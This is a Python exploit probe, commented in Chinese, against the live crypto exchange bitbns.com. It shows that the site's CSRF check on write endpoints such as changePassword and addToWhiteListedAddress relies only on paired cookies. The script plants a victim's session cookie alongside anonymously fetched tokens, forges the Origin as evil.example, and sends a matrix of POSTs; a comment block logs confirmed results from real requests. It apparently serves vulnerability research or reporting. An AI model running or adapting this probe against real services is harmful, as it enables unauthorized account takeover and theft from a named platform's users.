#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
bitbns.com /order/* 写端点 CSRF 判定链探针

原理
----
服务端 CSRF 闸门实际只校验「会话存在 + _csrf / XSRF-TOKEN 两个 cookie 成对且互相匹配」：
  * X-CSRF-Token / X-XSRF-TOKEN 请求头  -> 完全不参与判定
  * Origin / Referer                     -> 完全不校验
  * token 对子不与会话绑定（匿名 GET /order/isLoggedIn/ 即可自取一对新鲜值）
所以跨站伪造请求只要能把这三个 cookie 带进来（SameSite 缺失场景下需 cookie 注入原语），
就能穿过闸门直达业务 handler。

判据（唯一口径，不要混用其他错误码）
------------------------------------
REF#5 "Please reload the page or reopen the app"  -> 闸门拦截（会话缺失 / token 对子缺失或被篡改）
REF#2 "Oops ! Bank Account doesn't exists"        -> 已进入业务 handler，闸门放行

前置
----
1) 一个已登录的低权 bitbns 账号（零 KYC 即可：/order/register/ -> 邮件 OTP -> /order/submitOTPWithIPMail/）；
2) 受害者 session-new-memcache cookie 值；
3) 必须直连：requests 用 trust_env=False / curl 用 --noproxy '*'（mitmproxy 对该站 CONNECT 恒 502）；
4) 串行 >=3s，避开 Cloudflare 与 X-Ratelimit。

用法
----
  python3 bitbns_csrf_gate_probe.py --base https://bitbns.com --session '<session-new-memcache 值>'
  python3 bitbns_csrf_gate_probe.py --session '<值>' --endpoint /order/changePassword/ --body '<参数>'
"""

import argparse
import sys

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def new_session():
    s = requests.Session()
    s.trust_env = False            # 关键：绕开环境里的 mitmproxy / HTTP_PROXY
    s.proxies = {}
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
    })
    return s


def classify(text):
    if "REF#5" in text:
        return "GATE  (REF#5 闸门拦截)"
    if "REF#2" in text:
        return "PASS  (REF#2 到达业务 handler)"
    return "OTHER (" + text[:120].replace("\n", " ") + ")"


def probe(s, url, cookies, extra_headers, data):
    h = {"Content-Type": "application/x-www-form-urlencoded"}
    h.update(extra_headers or {})
    r = s.post(url, cookies=cookies, headers=h, data=data,
               timeout=25, allow_redirects=False)
    return r, classify(r.text)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://bitbns.com")
    ap.add_argument("--endpoint", default="/order/updateBankFlag/")
    ap.add_argument("--body", default="id=999999999&operation=1")
    ap.add_argument("--session", required=True,
                    help="session-new-memcache 的值（受害者会话）")
    ap.add_argument("--delay", type=float, default=3.0, help="请求间隔秒，默认 3")
    args = ap.parse_args()

    base = args.base.rstrip("/")
    url = base + args.endpoint

    # ---- 0) 匿名取一对新鲜 _csrf / XSRF-TOKEN（同时证明 token 不绑会话） ----
    s0 = new_session()
    r0 = s0.get(base + "/order/isLoggedIn/", timeout=25)
    print("[0] GET /order/isLoggedIn/ -> %s %s" % (r0.status_code, r0.text.strip()[:140]))
    try:
        raw = r0.raw.headers.getlist("Set-Cookie")
    except Exception:
        raw = [r0.headers.get("Set-Cookie", "")]
    for c in raw:
        if c:
            print("    Set-Cookie: " + c.replace(args.session, "<REDACTED>"))

    anon_csrf = s0.cookies.get("_csrf")
    anon_xsrf = s0.cookies.get("XSRF-TOKEN")
    if not anon_csrf or not anon_xsrf:
        print("[!] 未取到 _csrf / XSRF-TOKEN 对子，后续矩阵不可靠")
        sys.exit(1)
    print("    anon _csrf=%s...(len=%d)  XSRF-TOKEN=%s...(len=%d)"
          % (anon_csrf[:8], len(anon_csrf), anon_xsrf[:8], len(anon_xsrf)))

    victim = {"session-new-memcache": args.session}
    pair = {"_csrf": anon_csrf, "XSRF-TOKEN": anon_xsrf}
    full = dict(victim, **pair)          # 三 cookie 齐 = 闸门放行的必要条件

    s = new_session()
    rows = []

    def run(label, cookies, headers):
        r, v = probe(s, url, cookies, headers, args.body)
        rows.append((label, r.status_code, v))
        print("[%-34s] %s  %-30s %s" % (label, r.status_code, v,
                                        r.text.strip()[:110].replace("\n", " ")))
        return v

    print("\n=== A. 只改 CSRF 请求头（cookie 三件套不变） ===")
    run("A1 合法 X-CSRF-Token", full,
        {"X-CSRF-Token": anon_csrf, "Origin": base, "Referer": base + "/trade/"})
    run("A2 完全不带 CSRF 头", full,
        {"Origin": base, "Referer": base + "/trade/"})
    run("A3 伪造 X-CSRF-Token", full,
        {"X-CSRF-Token": "deadbeefdeadbeefdeadbeef", "Origin": base})
    run("A4 错误头名 X-XSRF-TOKEN", full,
        {"X-XSRF-TOKEN": anon_csrf, "Origin": base})

    print("\n=== B. cookie 精确剥离（全部不带 CSRF 头） ===")
    run("B1 无任何 cookie", {}, {})
    run("B2 仅 _csrf", {"_csrf": anon_csrf}, {})
    run("B3 仅 XSRF-TOKEN", {"XSRF-TOKEN": anon_xsrf}, {})
    run("B4 仅 session", victim, {})
    run("B5 session + _csrf", dict(victim, _csrf=anon_csrf), {})
    run("B6 session + XSRF-TOKEN", dict(victim, **{"XSRF-TOKEN": anon_xsrf}), {})
    run("B7 三 cookie 齐（正控）", full, {})
    run("B8 三齐但 _csrf 篡改", dict(full, _csrf="TAMPEREDtamperedTAMPERED"), {})
    run("B9 三齐但 XSRF-TOKEN 篡改", dict(full, **{"XSRF-TOKEN": "TAMPEREDtampered"}), {})

    print("\n=== C. 来源校验（Origin / Referer 伪造或缺失） ===")
    run("C1 Origin/Referer = evil.example", full,
        {"Origin": "https://evil.example", "Referer": "https://evil.example/x"})
    run("C2 完全不带 Origin / Referer", full, {})
    run("C3 evil Origin + 匿名自取 token 对子与受害者 session 混装", full,
        {"Origin": "https://evil.example", "Referer": "https://evil.example/x"})

    print("\n=== 汇总 ===")
    for label, code, v in rows:
        print("%-40s %s  %s" % (label, code, v))

    passes = sum(1 for _, _, v in rows if v.startswith("PASS"))
    print("\nPASS=%d / %d" % (passes, len(rows)))
    if passes >= 10:
        print("结论：CSRF 判定链仅依赖 cookie 成对，请求头与 Origin/Referer 全不参与，token 不绑会话。")
        print("      该层服务端强度为零；跨站实际利用还需 cookie 注入原语（SameSite 缺失 + 浏览器 Lax 默认）。")
    else:
        print("结论：与本条目不符（可能目标改版 / 通道不对 / 未取到有效会话），先复核 A1 正控是否为 REF#2。")


if __name__ == "__main__":
    main()

# ============================================================================
# 实测证据（2026-11-12，task#226 / finding_id=3059，findings.status=confirmed）
# ----------------------------------------------------------------------------
# 【A. 只改 CSRF 头】POST https://bitbns.com/order/updateBankFlag/  body=id=999999999&operation=1
#   A1 X-CSRF-Token: <_csrf cookie 值>         -> 200 [{"status":0,"msg":"Oops ! Bank Account doesn't exists","code":"REF#2"}]
#   A2 完全不带任何 CSRF 头                     -> 200 同上 REF#2（与 A1 逐字节同形）
#   A3 X-CSRF-Token: deadbeefdeadbeefdeadbeef   -> 200 同上 REF#2
#   A4 X-XSRF-TOKEN: <_csrf 值>（错误头名）     -> 200 同上 REF#2
#   同四态在 /order/verifyBankDetails/、/order/addMoreBankDetails/、
#   /order/addToWhiteListedAddress/、/order/changePassword/ 上亦全部同形，无一次 REF#5。
#
# 【B. cookie 精确剥离】
#   无任何 cookie / 仅 _csrf / 仅 XSRF-TOKEN / 仅 session / session+_csrf / session+XSRF -> 全部 REF#5
#     "Please reload the page or reopen the app"
#   session + _csrf + XSRF-TOKEN 三齐 -> REF#2（穿过闸门）
#   三齐但 _csrf 值篡改为 TAMPEREDtamperedTAMPERED -> REF#5
#   三齐但 XSRF-TOKEN 值篡改 -> REF#5
#   => 闸门 = 会话存在 + 两个 cookie 成对且互相匹配
#
# 【C. 来源不校验】
#   Origin: https://evil.example + Referer: https://evil.example/x + 三 cookie + 无 CSRF 头 -> 200 REF#2
#   完全不带 Origin 与 Referer -> 200 REF#2
#
# 【D. token 对子不与会话绑定】
#   匿名 GET /order/isLoggedIn/ -> 200 [{"status":0,"msg":"Not Logged in.","code":"REF#100"}]
#     并 Set-Cookie: _csrf=<24字符>; XSRF-TOKEN=<40字符>
#   把这对匿名 token + 受害者 session cookie 混装，Origin: evil.example，不带 CSRF 头 -> 200 REF#2
#
# 【E. Set-Cookie 属性（实测响应头原文）】
#   _csrf=<24字符>; Path=/                          -> 无 HttpOnly / 无 Secure / 无 SameSite
#   XSRF-TOKEN=<40字符>; Path=/; HttpOnly; Secure    -> 无 SameSite
#   session-new-memcache=s%3A...; Path=/; Expires=Sat, 21 Dec 2030 14:50:23 GMT; HttpOnly
#                                                    -> 无 Secure / 无 SameSite
#
# 【F. 影响边界（不夸大）】
#   已确证服务端 CSRF 判定链强度为零；现代 Chrome 对未设 SameSite 的 cookie 按 Lax 处理，
#   纯跨站表单在默认配置下不带 cookie，故实际跨站利用还需一个 cookie 注入原语
#   （兄弟子域 Cookie tossing / 子域 output encoding 问题）。
#   本轮账号零 KYC，银行类端点全部止于 REF#2 / REF#1 前置，
#   未取得「实际改掉他人收款地址」的证据，因此定级 medium 而非 high。
# ============================================================================